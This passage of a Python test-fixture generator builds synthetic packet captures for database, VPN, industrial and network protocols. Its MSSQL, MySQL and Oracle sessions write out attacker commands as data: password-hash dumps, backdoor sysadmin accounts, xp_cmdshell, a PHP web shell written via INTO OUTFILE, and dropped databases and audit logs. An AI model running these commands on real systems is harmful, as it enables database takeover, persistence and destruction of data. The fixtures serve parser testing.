    for request, reply in ((_tds_batch('SELECT name, password_hash FROM sys.sql_logins'), _tds_done(3)),
                           (_tds_batch("CREATE LOGIN backdoor WITH PASSWORD = 'Bd00r!x9z', CHECK_POLICY = OFF"), _tds_done()),
                           (_tds_batch('ALTER SERVER ROLE sysadmin ADD MEMBER backdoor'), _tds_done()),
                           (_tds_batch("EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE"), _tds_done()),
                           (_tds_batch("EXEC xp_cmdshell 'whoami'"),
                            _tds_error(15281, "SQL Server blocked access to procedure 'sys.xp_cmdshell'.", 16) + _tds_done(error=True)),
                           (_tds_batch('DROP DATABASE shop'), _tds_done()),
                           (_tds_executesql('SELECT name FROM sys.databases WHERE name = @P1'), _tds_done(1)),
                           (_tds_procedure('dbo.p_GetOrders'), _tds_done(12))):
        session += [(True, request), (False, _tds(4, reply))]
    login_only = [(True, _tds_prelogin(0x12, 0)), (False, _tds_prelogin(4, 0)),
                  (True, _tds(0x12, b'\x16\x03\x03\x00\x10' + bytes(16))), (False, _tds(4, _tds_loginack() + _tds_done())),
                  (True, _tds_batch('SELECT 1')), (False, _tds(4, _tds_done(1)))]
    everything = [(True, _tds_prelogin(0x12, 0)), (False, _tds_prelogin(4, 3)), (True, _tds(0x12, b'\x16\x03\x03\x00\x10' + bytes(16)))]
    return (tcp_segments(CLIENT, MSSQL_SERVER, 42400, 1433, failed) + tcp_segments(CLIENT, MSSQL_SERVER, 42401, 1433, session)
            + tcp_segments(CLIENT, MSSQL_SERVER, 42402, 1433, login_only) + tcp_segments(CLIENT, MSSQL_SERVER, 42403, 1433, everything))


def write_mssql_pcap(path):
    write_pcap(path, mssql_packets())


# ---------------------------------------------------------------- MySQL
#
# Shaped on a capture of MariaDB 11.8 and the mysql client. CLIENT:42300
# logs in as app with the wrong password (1045). CLIENT:42301 logs in as
# app to shop and reads customers twice and mysql.user's password hashes,
# creates a user (its password Bd00r!) and grants it everything, writes a
# PHP web shell with INTO OUTFILE, queries a table that isn't there
# (1146), drops the database, and sets app's password. CLIENT:42302 logs
# in as root with no password. CLIENT:42303 asks for TLS before logging in.

MYSQL_SERVER = '198.51.100.99'


def _mysql(seq, payload):
    return struct.pack('<I', len(payload))[:3] + bytes([seq]) + payload


def _mysql_lenenc(data):
    return bytes([len(data)]) + data


def _mysql_greeting():
    salt = b'abcdefgh'
    return _mysql(0, b'\x0a' + b'11.8.6-MariaDB-0+deb13u1\x00' + struct.pack('<I', 31) + salt + b'\x00'
                  + struct.pack('<HBHH', 0xf7fe, 45, 0x0002, 0x81ff) + b'\x15' + b'\x00' * 10 + b'ijklmnopqrst\x00'
                  + b'mysql_native_password\x00')


def _mysql_login(user, database=None, password=True, ssl=False):
    caps = 0x001aa285 | (0x08 if database else 0) | (0x800 if ssl else 0)
    head = struct.pack('<IIB', caps, 16777216, 45) + b'\x00' * 23
    if ssl:
        return _mysql(1, head)
    attrs = b''.join(_mysql_lenenc(k.encode()) + _mysql_lenenc(v.encode()) for k, v in
                     (('_os', 'Linux'), ('_client_name', 'libmariadb'), ('_pid', '1649'), ('_client_version', '3.4.9'),
                      ('_platform', 'x86_64'), ('program_name', 'mysql')))
    auth = bytes(range(1, 21)) if password else b''
    return _mysql(1, head + user.encode() + b'\x00' + _mysql_lenenc(auth) + (database.encode() + b'\x00' if database else b'')
                  + b'mysql_native_password\x00' + _mysql_lenenc(attrs))


def _mysql_ok(seq, rows=0):
    return _mysql(seq, b'\x00' + bytes([rows, 0]) + struct.pack('<HH', 0x0002, 0))


def _mysql_err(seq, code, state, message):
    return _mysql(seq, b'\xff' + struct.pack('<H', code) + b'#' + state.encode() + message.encode())


def _mysql_rows(column, rows):
    lenenc = _mysql_lenenc
    definition = (lenenc(b'def') + lenenc(b'shop') + lenenc(b't') + lenenc(b't') + lenenc(column.encode())
                  + lenenc(column.encode()) + b'\x0c' + struct.pack('<HIBHB', 45, 160, 253, 0, 0) + b'\x00\x00')
    eof = lambda seq: _mysql(seq, b'\xfe\x00\x00\x02\x00')
    out = _mysql(1, b'\x01') + _mysql(2, definition) + eof(3)
    for i, row in enumerate(rows):
        out += _mysql(4 + i, lenenc(row.encode()))
    return out + eof(4 + len(rows))


def mysql_packets():
    query = lambda sql: _mysql(0, b'\x03' + sql.encode())
    failed = [(False, _mysql_greeting()), (True, _mysql_login('app', password=True)),
              (False, _mysql_err(2, 1045, '28000', "Access denied for user 'app'@'10.1.0.10' (using password: YES)"))]
    session = [(False, _mysql_greeting()), (True, _mysql_login('app', 'shop')), (False, _mysql_ok(2))]
    for sql, reply in (('SELECT * FROM customers', _mysql_rows('name', ['Ann', 'Bob'])),
                       ('SELECT * FROM customers', _mysql_rows('name', ['Ann', 'Bob'])),
                       ('SELECT user, host, password FROM mysql.user', _mysql_rows('user', ['root', 'app'])),
                       ("CREATE USER 'backdoor'@'%' IDENTIFIED BY 'Bd00r!'", _mysql_ok(1)),
                       ("GRANT ALL PRIVILEGES ON *.* TO 'backdoor'@'%' WITH GRANT OPTION", _mysql_ok(1)),
                       ("""SELECT '<?php system($_GET["c"]); ?>' INTO OUTFILE '/var/www/html/shell.php'""", _mysql_ok(1, 1)),
                       ('SELECT * FROM nosuchtable', _mysql_err(1, 1146, '42S02', "Table 'shop.nosuchtable' doesn't exist")),
                       ('DROP DATABASE shop', _mysql_ok(1, 1)),
                       ("SET PASSWORD FOR 'app'@'%' = PASSWORD('n3wPass')", _mysql_ok(1))):
        session += [(True, query(sql)), (False, reply)]
    session.append((True, _mysql(0, b'\x01')))
    root = [(False, _mysql_greeting()), (True, _mysql_login('root', password=False)), (False, _mysql_ok(2)),
            (True, query('select @@version_comment limit 1')), (False, _mysql_rows('@@version_comment', ['Debian']))]
    ssl = [(False, _mysql_greeting()), (True, _mysql_login('', ssl=True)), (True, b'\x16\x03\x01\x00\x05' + bytes(5))]
    return (tcp_segments(CLIENT, MYSQL_SERVER, 42300, 3306, failed) + tcp_segments(CLIENT, MYSQL_SERVER, 42301, 3306, session)
            + tcp_segments(CLIENT, MYSQL_SERVER, 42302, 3306, root) + tcp_segments(CLIENT, MYSQL_SERVER, 42303, 3306, ssl))


def write_mysql_pcap(path):
    write_pcap(path, mysql_packets())


# ---------------------------------------------------------------- Oracle TNS
#
# CLIENT:41500 connects to TNS_SERVER's listener for service FIXDB and logs
# in as sys from sqlplus on host attacker (OS user mallory), then creates
# a user (its password S3cret!), grants it DBA, reads payroll twice, runs
# a long query sent in chunks that fails (ORA-00942), drops a table and
# inserts a row. CLIENT:41501 logs in as system and is refused (ORA-01017).
# CLIENT:41502 asks for SID ORCLX, which the listener doesn't know
# (ERR=12505), CLIENT:41503 sends the listener a version command, and
# CLIENT:41504 is redirected to another port.

TNS_SERVER = '198.51.100.96'
TNS_LONG_QUERY = ('SELECT owner, table_name, num_rows FROM dba_tables WHERE owner NOT IN '
                  "('SYS', 'SYSTEM', 'OUTLN', 'DBSNMP') AND num_rows > 1000 ORDER BY num_rows DESC")


def _tns(kind, body):
    return struct.pack('!HHBBH', 8 + len(body), 0, kind, 0, 0) + body


def _tns_connect(descriptor):
    data = descriptor.encode()
    return _tns(1, struct.pack('!HHHHHHHHHHIBB', 314, 300, 0x0c41, 8192, 32767, 0x7f08, 0, 0x0100, len(data), 34,
                               2048, 0x41, 0x41) + data)


def _tns_data(payload):
    return _tns(6, b'\x00\x00' + payload)


def _tns_kv(name, value=''):
    out = struct.pack('<I', len(name)) + bytes([len(name)]) + name.encode()
    out += struct.pack('<I', len(value)) + bytes([len(value)]) + value.encode() if value else b'\x00' * 4
    return out + b'\x00' * 4


def _tns_login(function, user, pairs):
    return _tns_data(bytes([3, function, 2, 1, 1, 0, 0, 0, 1, 1, 1, 1]) + bytes([len(user)]) + user.encode()
                     + b''.join(_tns_kv(*pair) for pair in pairs))


def _tns_sql_call(sql, chunked=False):
    text = sql.encode()
    if chunked:
        string = b'\xfe' + b''.join(bytes([len(text[i:i + 64])]) + text[i:i + 64] for i in range(0, len(text), 64)) + b'\x00'
    else:
        string = bytes([len(text)]) + text
    return _tns_data(b'\x03\x5e\x05\x61\x80\x00\x00\x00\x00\x00\x00\x01' + string + b'\x01\x00\x00\x00\x00')


def _tns_reply(error=None):
    return _tns_data(b'\x04\x01\x00\x00\x00\x00\x00\x00' + (error.encode() + b'\n' if error else b''))


def _tns_session(user, final):
    keys = [('AUTH_TERMINAL', 'pts/1'), ('AUTH_PROGRAM_NM', 'sqlplus@attacker (TNS V1-V3)'),
            ('AUTH_MACHINE', 'attacker'), ('AUTH_PID', '4242'), ('AUTH_SID', 'mallory')]
    return [(True, _tns_login(0x76, user, keys)),
            (False, _tns_data(b'\x08\x02' + _tns_kv('AUTH_SESSKEY', 'AB' * 32) + _tns_kv('AUTH_VFR_DATA'))),
            (True, _tns_login(0x73, user, [('AUTH_SESSKEY', 'CD' * 32), ('AUTH_PASSWORD', 'EF' * 32)] + keys)),
            (False, final)]


def tns_packets():
    descriptor = ('(DESCRIPTION=(ADDRESS=(PROTOCOL=TCP)(HOST=198.51.100.96)(PORT=1521))(CONNECT_DATA=(SERVICE_NAME=FIXDB)'
                  '(CID=(PROGRAM=sqlplus@attacker)(HOST=attacker)(USER=mallory))))')
    accept = _tns(2, struct.pack('!HHHHHHHBB', 314, 0x0c01, 8192, 32767, 0x0100, 0, 24, 0x41, 0x41))
    welcome = _tns_data(b'\x08\x05' + _tns_kv('AUTH_VERSION_STRING', '- Production') + _tns_kv('AUTH_SESSION_ID', '42')
                        + _tns_kv('AUTH_DBNAME', 'FIXDB') + _tns_kv('AUTH_INSTANCENAME', 'fixdb1')
                        + _tns_kv('AUTH_SC_SERVER_HOST', 'dbhost'))
    session = [(True, _tns_connect(descriptor)), (False, accept)] + _tns_session('sys', welcome)
    for sql, chunked, error in (('create user backdoor identified by S3cret!', False, None),
                                ('grant dba to backdoor', False, None), ('SELECT * FROM payroll', False, None),
                                ('SELECT * FROM payroll', False, 'ORA-01403: no data found'),
                                (TNS_LONG_QUERY, True, 'ORA-00942: table or view does not exist'),
                                ('drop table audit_log', False, None), ('insert into payroll values (1, 99000)', False, None)):
        session += [(True, _tns_sql_call(sql, chunked)), (False, _tns_reply(error))]
    refused_login = [(True, _tns_connect(descriptor)), (False, accept)] + _tns_session(
        'system', _tns_reply('ORA-01017: invalid username/password; logon denied'))
    unknown = [(True, _tns_connect('(DESCRIPTION=(CONNECT_DATA=(SID=ORCLX)(CID=(PROGRAM=odat)(HOST=attacker)(USER=mallory)))'
                                   '(ADDRESS=(PROTOCOL=TCP)(HOST=198.51.100.96)(PORT=1521)))')),
               (False, _tns(4, b'\x22\x00' + struct.pack('!H', 56) + b'(DESCRIPTION=(TMP=)(VSNNUM=153092352)(ERR=12505))'))]
    command = [(True, _tns_connect('(CONNECT_DATA=(COMMAND=version))')),
               (False, _tns(4, b'\x22\x00' + struct.pack('!H', 62)
                            + b'(DESCRIPTION=(TMP=)(VSNNUM=318767104)(ERR=0)(ALIAS=LISTENER))'))]
    redirect = b'(ADDRESS=(PROTOCOL=tcp)(HOST=198.51.100.96)(PORT=40123))'
    redirected = [(True, _tns_connect(descriptor)), (False, _tns(5, struct.pack('!H', len(redirect)) + redirect))]
    return (tcp_segments(CLIENT, TNS_SERVER, 41500, 1521, session) + tcp_segments(CLIENT, TNS_SERVER, 41501, 1521, refused_login)
            + tcp_segments(CLIENT, TNS_SERVER, 41502, 1521, unknown) + tcp_segments(CLIENT, TNS_SERVER, 41503, 1521, command)
            + tcp_segments(CLIENT, TNS_SERVER, 41504, 1521, redirected))


def write_tns_pcap(path):
    write_pcap(path, tns_packets())


# ---------------------------------------------------------------- OpenVPN
#
# A client (CLIENT:40500) opens an OpenVPN session over UDP with
# OPENVPN_SERVER: the hard resets, a TLS 1.2 handshake inside the control
# channel (the server's certificate is the fixtures' self-signed
# DTLS_CERTIFICATE), then data both ways, the last under a renegotiated
# key. Another host (OPENVPN_RETRIER:40600) sends three hard resets, with
# new session IDs, that nothing answers.

OPENVPN_SERVER, OPENVPN_RETRIER = '198.51.100.94', '10.1.0.77'


def _openvpn_control(opcode, session, packet_id, payload=b'', acks=(), remote=b''):
    ack = bytes([len(acks)]) + b''.join(struct.pack('!I', a) for a in acks) + (remote if acks else b'')
    return bytes([opcode << 3]) + session + ack + struct.pack('!I', packet_id) + payload


def openvpn_packets():
    client, server = bytes.fromhex('1122334455667788'), bytes.fromhex('a1a2a3a4a5a6a7a8')
    out = [
        (CLIENT, OPENVPN_SERVER, 40500, 1194, _openvpn_control(7, client, 0)),
        (OPENVPN_SERVER, CLIENT, 1194, 40500, _openvpn_control(8, server, 0, acks=(0,), remote=client)),
        (CLIENT, OPENVPN_SERVER, 40500, 1194, _openvpn_control(4, client, 1, _tls12_client_hello('vpn.example'),
                                                               acks=(0,), remote=server)),
        (OPENVPN_SERVER, CLIENT, 1194, 40500, _openvpn_control(4, server, 1, _tls12_server_flight(), acks=(1,),
                                                               remote=client)),
    ]
    data = lambda key, n: bytes([9 << 3 | key]) + b'\x00\x00\x01' + bytes(range(n))
    out += [(CLIENT, OPENVPN_SERVER, 40500, 1194, data(0, 60)), (OPENVPN_SERVER, CLIENT, 1194, 40500, data(0, 80)),
            (CLIENT, OPENVPN_SERVER, 40500, 1194, data(1, 60)), (OPENVPN_SERVER, CLIENT, 1194, 40500, data(1, 80))]
    out += [(OPENVPN_RETRIER, OPENVPN_SERVER, 40600, 1194, _openvpn_control(7, bytes([i]) * 8, 0)) for i in range(1, 4)]
    return [_udp_packet(*p) for p in out]


def write_openvpn_pcap(path):
    write_pcap(path, openvpn_packets())


# ---------------------------------------------------------------- WireGuard
#
# CLIENT:40700 and WG_SERVER:51820 complete a handshake, send data each
# way (a keepalive among it) and rekey - the server initiating this time.
# WG_RETRIER:40800 sends three initiations that nothing answers. WG_MID's
# tunnel was up before the capture started: data only, two packets each
# way, each side to one receiver index. And WG_STRAY sends one packet that
# merely has data's shape.

WG_SERVER, WG_RETRIER, WG_MID, WG_STRAY = '198.51.100.95', '10.1.0.78', '10.1.0.79', '10.1.0.80'


def _wg_initiation(sender):
    return b'\x01\x00\x00\x00' + struct.pack('<I', sender) + bytes(range(32)) + b'\x11' * 48 + b'\x22' * 28 + \
        b'\x33' * 16 + b'\x00' * 16


def _wg_response(sender, receiver):
    return b'\x02\x00\x00\x00' + struct.pack('<II', sender, receiver) + bytes(range(32, 64)) + b'\x44' * 16 + \
        b'\x55' * 16 + b'\x00' * 16


def _wg_data(receiver, counter, blocks=4):
    return b'\x04\x00\x00\x00' + struct.pack('<IQ', receiver, counter) + b'\x66' * (16 * blocks)


def wireguard_packets():
    out = [(CLIENT, WG_SERVER, 40700, 51820, _wg_initiation(0x1111)),
           (WG_SERVER, CLIENT, 51820, 40700, _wg_response(0x2222, 0x1111)),
           (CLIENT, WG_SERVER, 40700, 51820, _wg_data(0x2222, 0)),
           (WG_SERVER, CLIENT, 51820, 40700, _wg_data(0x1111, 0)),
           (CLIENT, WG_SERVER, 40700, 51820, _wg_data(0x2222, 1, blocks=1)),      # a keepalive
           (WG_SERVER, CLIENT, 51820, 40700, _wg_initiation(0x3333)),
           (CLIENT, WG_SERVER, 40700, 51820, _wg_response(0x4444, 0x3333)),
           (WG_SERVER, CLIENT, 51820, 40700, _wg_data(0x4444, 0))]
    out += [(WG_RETRIER, WG_SERVER, 40800, 51820, _wg_initiation(0x5550 + i)) for i in range(3)]
    for i in range(2):
        out += [(WG_MID, WG_SERVER, 40900, 51820, _wg_data(0x6666, 100 + i)),
                (WG_SERVER, WG_MID, 51820, 40900, _wg_data(0x7777, 200 + i))]
    out.append((WG_STRAY, WG_SERVER, 41000, 44450, _wg_data(0x8888, 959158, blocks=8)))
    return [_udp_packet(*p) for p in out]


def write_wireguard_pcap(path):
    write_pcap(path, wireguard_packets())


# ---------------------------------------------------------------- PROFINET DCP
#
# An engineering station (PN_ENGINEERING) asks every PROFINET device to
# identify itself, and one PLC (PN_DEVICE) answers: plc-line1, an S7-1500
# (Siemens, vendor 0x002a), an IO controller at 192.168.0.20. The station
# then readdresses it permanently to 10.9.9.9 (ok), and tells it to reset
# to factory (refused - in operation). Another controller (PN_CONTROLLER)
# looks for plc-line2 twice, unanswered.

PN_ENGINEERING, PN_DEVICE, PN_CONTROLLER = '00:1b:1b:00:00:01', '00:0e:8c:00:00:02', '00:1b:1b:00:00:03'
_PN_MULTICAST = '01:0e:cf:00:00:00'


def _pn_block(option, suboption, data):
    block = struct.pack('!BBH', option, suboption, len(data)) + data
    return block + (b'\x00' if len(data) % 2 else b'')


def _pn_dcp(src, dst, frame_id, service, kind, xid, blocks, delay=0):
    data = b''.join(blocks)
    dcp = struct.pack('!HBBIHH', frame_id, service, kind, xid, delay, len(data)) + data
    frame = bytes.fromhex(dst.replace(':', '')) + bytes.fromhex(src.replace(':', '')) + b'\x88\x92' + dcp
    return frame + b'\x00' * max(0, 60 - len(frame))


def pn_dcp_packets():
    ip = lambda info, addresses: _pn_block(1, 2, struct.pack('!H', info) + b''.join(socket.inet_aton(a) for a in addresses))
    identify = _pn_dcp(PN_ENGINEERING, _PN_MULTICAST, 0xfefe, 5, 0, 1, [_pn_block(0xff, 0xff, b'')], delay=1)
    answer = _pn_dcp(PN_DEVICE, PN_ENGINEERING, 0xfeff, 5, 1, 1, [
        _pn_block(2, 2, b'\x00\x00plc-line1'), _pn_block(2, 1, b'\x00\x00S7-1500'),
        _pn_block(2, 3, b'\x00\x00' + struct.pack('!HH', 0x002a, 0x010e)), _pn_block(2, 4, b'\x00\x00\x02\x00'),
        ip(1, ('192.168.0.20', '255.255.255.0', '192.168.0.1'))])
    readdress = _pn_dcp(PN_ENGINEERING, PN_DEVICE, 0xfefd, 4, 0, 2, [ip(1, ('10.9.9.9', '255.255.255.0', '10.9.9.1'))])
    readdressed = _pn_dcp(PN_DEVICE, PN_ENGINEERING, 0xfefd, 4, 1, 2, [_pn_block(5, 4, b'\x01\x02\x00')])
    reset = _pn_dcp(PN_ENGINEERING, PN_DEVICE, 0xfefd, 4, 0, 3, [_pn_block(5, 6, b'\x00\x02')])
    refused = _pn_dcp(PN_DEVICE, PN_ENGINEERING, 0xfefd, 4, 1, 3, [_pn_block(5, 4, b'\x05\x06\x06')])
    lookup = [_pn_dcp(PN_CONTROLLER, _PN_MULTICAST, 0xfefe, 5, 0, 0x100 + i, [_pn_block(2, 2, b'plc-line2')], delay=1)
              for i in range(2)]
    return [identify, answer, readdress, readdressed, reset, refused] + lookup


def write_pn_dcp_pcap(path):
    write_pcap(path, pn_dcp_packets())


# ---------------------------------------------------------------- Windows Browser
#
# NetBIOS datagrams to UDP 138 in workgroup/domain FIXTUREDOM: a workstation
# (BROWSER_WORKSTATION, WS1) announcing itself twice, a domain controller
# (BROWSER_DC, DC1) as local master browser, WS1 calling an election, and
# WS1 asking for announcements.

BROWSER_WORKSTATION, BROWSER_DC = '10.1.0.31', '10.1.0.32'
_BROWSER_BROADCAST = '10.1.255.255'


def _browser_datagram(src, source_name, payload, dgram_id):
    name = b'\\MAILSLOT\\BROWSE\x00'
    data_offset = 32 + 1 + 34 + 2 + len(name)
    words = struct.pack('<HHHHBBHIHHHHHBB', 0, len(payload), 0, 0, 0, 0, 0, 0, 0, 0, 0, len(payload), data_offset,
                        3, 0) + struct.pack('<HHH', 1, 1, 2)
    smb = b'\xffSMB\x25' + b'\x00' * 27 + bytes([len(words) // 2]) + words \
        + struct.pack('<H', len(name) + len(payload)) + name + payload
    body = _nbns_name(source_name, 0x00) + _nbns_name('FIXTUREDOM', 0x1d) + smb
    header = struct.pack('!BBH4sHHH', 0x11, 0x02, dgram_id, socket.inet_aton(src), 138, len(body), 0)
    return _udp_packet(src, _BROWSER_BROADCAST, 138, 138, header + body)


def _announcement(command, name, server_type, comment):
    return (bytes([command, 1]) + struct.pack('<I', 720000) + name.encode().ljust(16, b'\x00')
            + bytes([10, 0]) + struct.pack('<I', server_type) + bytes([15, 1]) + struct.pack('<H', 0xaa55)
            + comment.encode() + b'\x00')


def browser_packets():
    workstation = _announcement(0x01, 'WS1', 0x1003, 'Accounting PC')            # workstation, server, NT workstation
    master = _announcement(0x0f, 'DC1', 0x4802b, '')                            # ... domain controller, master browser
    election = bytes([0x08, 1]) + struct.pack('<III', 0x20010f03, 60000, 0) + b'WS1\x00'
    request = bytes([0x02, 0]) + b'WS1\x00'
    return [_browser_datagram(BROWSER_WORKSTATION, 'WS1', workstation, 1),
            _browser_datagram(BROWSER_WORKSTATION, 'WS1', workstation, 2),
            _browser_datagram(BROWSER_DC, 'DC1', master, 3),
            _browser_datagram(BROWSER_WORKSTATION, 'WS1', election, 4),
            _browser_datagram(BROWSER_WORKSTATION, 'WS1', request, 5)]


def write_browser_pcap(path):
    write_pcap(path, browser_packets())


# ---------------------------------------------------------------- LLDP and CDP
#
# A switch (NEIGHBOR_SWITCH) announcing its port Gi1/0/1 by LLDP twice and
# by CDP once, and a PLC (NEIGHBOR_PLC) announcing itself by LLDP - with
# a locally assigned chassis ID (its station name) and LLDP-MED inventory
# - then shutting its port down (time to live 0).

NEIGHBOR_SWITCH, NEIGHBOR_PLC = '00:1b:21:00:00:01', '00:1b:21:00:00:02'


def _mac(text):
    return bytes.fromhex(text.replace(':', ''))


def _lldp_tlv(kind, value):
    return struct.pack('!H', kind << 9 | len(value)) + value


def _lldp(src, tlvs):
    return _mac('01:80:c2:00:00:0e') + _mac(src) + struct.pack('!H', 0x88cc) + b''.join(tlvs) + _lldp_tlv(0, b'')


def _lldp_switch():
    return _lldp(NEIGHBOR_SWITCH, [
        _lldp_tlv(1, b'\x04' + _mac(NEIGHBOR_SWITCH)), _lldp_tlv(2, b'\x05Gi1/0/1'), _lldp_tlv(3, b'\x00\x78'),
        _lldp_tlv(4, b'Uplink to plant floor'), _lldp_tlv(5, b'sw1.example'),
        _lldp_tlv(6, b'Fixture Switch OS 1.0\nBuilt 2026-01-01'),
        _lldp_tlv(7, struct.pack('!HH', 0x14, 0x14)),                                 # bridge, router
        _lldp_tlv(8, b'\x05\x01' + socket.inet_aton('10.1.0.1') + b'\x02\x00\x00\x00\x01\x00'),
        _lldp_tlv(127, b'\x00\x80\xc2\x01' + struct.pack('!H', 10))])                 # port VLAN 10


def _lldp_plc(ttl):
    med = [_lldp_tlv(127, b'\x00\x12\xbb' + bytes([subtype]) + text) for subtype, text in
           ((5, b'HW 3'), (6, b'FW 2.1'), (8, b'SN-0042'), (9, b'Fixture Automation'), (10, b'PLC-100'))]
    return _lldp(NEIGHBOR_PLC, [
        _lldp_tlv(1, b'\x07plc-1   line 2'), _lldp_tlv(2, b'\x07port-001'), _lldp_tlv(3, struct.pack('!H', ttl)),
        _lldp_tlv(7, struct.pack('!HH', 0x80, 0x80))] + med)                          # station only


def _cdp_tlv(kind, value):
    return struct.pack('!HH', kind, 4 + len(value)) + value


def _cdp_switch():
    address = struct.pack('!I', 1) + b'\x01\x01\xcc' + struct.pack('!H', 4) + socket.inet_aton('10.1.0.1')
    tlvs = (_cdp_tlv(1, b'sw1') + _cdp_tlv(5, b'Fixture IOS 15.2') + _cdp_tlv(6, b'cisco WS-C2960-24TT')
            + _cdp_tlv(2, address) + _cdp_tlv(3, b'GigabitEthernet1/0/1') + _cdp_tlv(4, struct.pack('!I', 0x28))
            + _cdp_tlv(9, b'PLANT') + _cdp_tlv(0x0a, struct.pack('!H', 10)) + _cdp_tlv(0x0b, b'\x01'))
    header = bytes([2, 180]) + b'\x00\x00' + tlvs
    cdp = header[:2] + struct.pack('!H', _checksum(header)) + header[4:]
    llc = b'\xaa\xaa\x03\x00\x00\x0c\x20\x00' + cdp
    return _mac('01:00:0c:cc:cc:cc') + _mac(NEIGHBOR_SWITCH) + struct.pack('!H', len(llc)) + llc


def neighbor_packets():
    return [_lldp_switch(), _lldp_plc(20), _cdp_switch(), _lldp_switch(), _lldp_plc(0)]


def write_neighbor_pcap(path):
    write_pcap(path, neighbor_packets())


# ---------------------------------------------------------------- DHCPv6
#
# A client (DHCPV6_CLIENT, MAC 00:1b:21:00:00:10) getting an address from
# DHCPV6_SERVER: Solicit, Advertise, Request, Reply - and a Windows
# laptop (DHCPV6_LAPTOP) soliciting twice with the same transaction ID,
# its hostname and vendor class given, and nobody answering.

DHCPV6_CLIENT, DHCPV6_SERVER, DHCPV6_LAPTOP = 'fe80::21b:21ff:fe00:10', 'fe80::1', 'fe80::21b:21ff:fe00:20'
_DHCPV6_ALL_SERVERS = 'ff02::1:2'


def _udp6_packet(src, dst, sport, dport, payload):
    s, d = socket.inet_pton(socket.AF_INET6, src), socket.inet_pton(socket.AF_INET6, dst)
    udp = struct.pack('!HHHH', sport, dport, 8 + len(payload), 0) + payload
    pseudo = s + d + struct.pack('!I3xB', len(udp), 17)
    udp = udp[:6] + struct.pack('!H', _checksum(pseudo + udp) or 0xffff) + udp[8:]
    ip = struct.pack('!IHBB', 0x60000000, len(udp), 17, 64) + s + d
    return b'\x33\x33\x00\x01\x00\x02' + b'\x11' * 6 + struct.pack('!H', 0x86dd) + ip + udp


def _dhcpv6_option(code, value):
    return struct.pack('!HH', code, len(value)) + value


def _duid(mac):
    return struct.pack('!HHI', 1, 1, 600000000) + bytes.fromhex(mac.replace(':', ''))      # DUID-LLT, Ethernet


def _dhcpv6(src, dst, kind, xid, options):
    sport, dport = (546, 547) if dst == _DHCPV6_ALL_SERVERS else (547, 546)
    return _udp6_packet(src, dst, sport, dport, bytes([kind]) + xid.to_bytes(3, 'big') + b''.join(options))


def dhcpv6_packets():
    client_id = _dhcpv6_option(1, _duid('00:1b:21:00:00:10'))
    server_id = _dhcpv6_option(2, _duid('00:1b:21:00:00:01'))
    address = _dhcpv6_option(5, socket.inet_pton(socket.AF_INET6, '2001:db8::10') + struct.pack('!II', 3600, 7200))
    ia_na = _dhcpv6_option(3, struct.pack('!III', 1, 1800, 2880) + address)
    dns = _dhcpv6_option(23, socket.inet_pton(socket.AF_INET6, '2001:db8::53'))
    search = _dhcpv6_option(24, b'\x07example\x03com\x00')
    success = _dhcpv6_option(13, struct.pack('!H', 0) + b'All addresses assigned')
    laptop = [_dhcpv6_option(1, _duid('00:1b:21:00:00:20')), _dhcpv6_option(3, struct.pack('!III', 2, 0, 0)),
              _dhcpv6_option(39, b'\x00\x06LAPTOP\x07example\x03com\x00'),
              _dhcpv6_option(16, struct.pack('!IH', 311, 8) + b'MSFT 5.0')]
    return [_dhcpv6(DHCPV6_CLIENT, _DHCPV6_ALL_SERVERS, 1, 0x000101, [client_id, ia_na]),
            _dhcpv6(DHCPV6_SERVER, DHCPV6_CLIENT, 2, 0x000101, [client_id, server_id, ia_na, dns, search]),
            _dhcpv6(DHCPV6_CLIENT, _DHCPV6_ALL_SERVERS, 3, 0x000102, [client_id, server_id, ia_na]),
            _dhcpv6(DHCPV6_SERVER, DHCPV6_CLIENT, 7, 0x000102, [client_id, server_id, ia_na, dns, search, success]),
            _dhcpv6(DHCPV6_LAPTOP, _DHCPV6_ALL_SERVERS, 1, 0x00abcd, laptop),
            _dhcpv6(DHCPV6_LAPTOP, _DHCPV6_ALL_SERVERS, 1, 0x00abcd, laptop)]


def write_dhcpv6_pcap(path):
    write_pcap(path, dhcpv6_packets())


# ---------------------------------------------------------------- Syslog
#
# Messages to a collector (SYSLOG_COLLECTOR) on UDP 514 in each form: RFC
# 3164 with a program[pid] tag, RFC 3164 with no timestamp or host (a
# Cisco ASA's), RFC 5424 with structured data, one with no <PRI>, and one
# too long to keep whole.

SYSLOG_SWITCH, SYSLOG_FIREWALL, SYSLOG_SERVER, SYSLOG_COLLECTOR = '10.1.0.2', '10.1.0.1', '10.1.0.3', '10.1.0.50'


def syslog_packets():
    messages = [
        (SYSLOG_SWITCH, b'<38>Oct 10 14:02:15 sw-core sshd[812]: Failed password for admin from 10.1.0.77 port 51122 ssh2'),
        (SYSLOG_FIREWALL, b'<190>%ASA-6-302013: Built inbound TCP connection 1 for outside:198.51.100.7/5 to inside:10.1.0.20/80'),
        (SYSLOG_SERVER, b'<165>1 2026-10-10T14:02:15.003Z app1.example.com evntslog - ID47 '
                        b'[exampleSDID@32473 iut="3" eventSource="Application" eventID="1011"] \xef\xbb\xbfAn application event'),
        (SYSLOG_SERVER, b'no priority here at all'),
        (SYSLOG_SWITCH, b'<14>Oct 10 14:03:00 sw-core logger: ' + b'x' * 3000),
    ]
    return [_udp_packet(src, SYSLOG_COLLECTOR, 51400 + i, 514, message) for i, (src, message) in enumerate(messages)]


def write_syslog_pcap(path):
    write_pcap(path, syslog_packets())


# ---------------------------------------------------------------- DTLS
#
# A WebRTC-style DTLS 1.2 handshake (DTLS_CLIENT to DTLS_SERVER, port
# 4433): ClientHello with SNI dtls.example, ALPN webrtc and two SRTP
# profiles; the server's cookie challenge; the ClientHello again with the
# cookie; ServerHello (ECDHE-ECDSA AES-128-GCM, one SRTP profile), the
# certificate below and ServerHelloDone; then both sides' ChangeCipherSpec
# and encrypted Finished. And a scanner's ClientHello nobody answered.

DTLS_CLIENT, DTLS_SERVER, DTLS_SCANNER = '10.1.0.30', '10.1.0.40', '198.51.100.7'
# Self-signed, C=US, O=Fixture Ltd, CN=dtls.example, serial 1234ABCD, SANs
# dtls.example and vpn.example (openssl req -x509, prime256v1)
DTLS_CERTIFICATE = bytes.fromhex(
    '308201df30820185a00302010202041234abcd300a06082a8648ce3d040302303a310b300906035504061302555331143012'
    '060355040a0c0b46697874757265204c74643115301306035504030c0c64746c732e6578616d706c65301e170d3236313031'
    '303230343030395a170d3336313030373230343030395a303a310b300906035504061302555331143012060355040a0c0b46'
    '697874757265204c74643115301306035504030c0c64746c732e6578616d706c653059301306072a8648ce3d020106082a86'
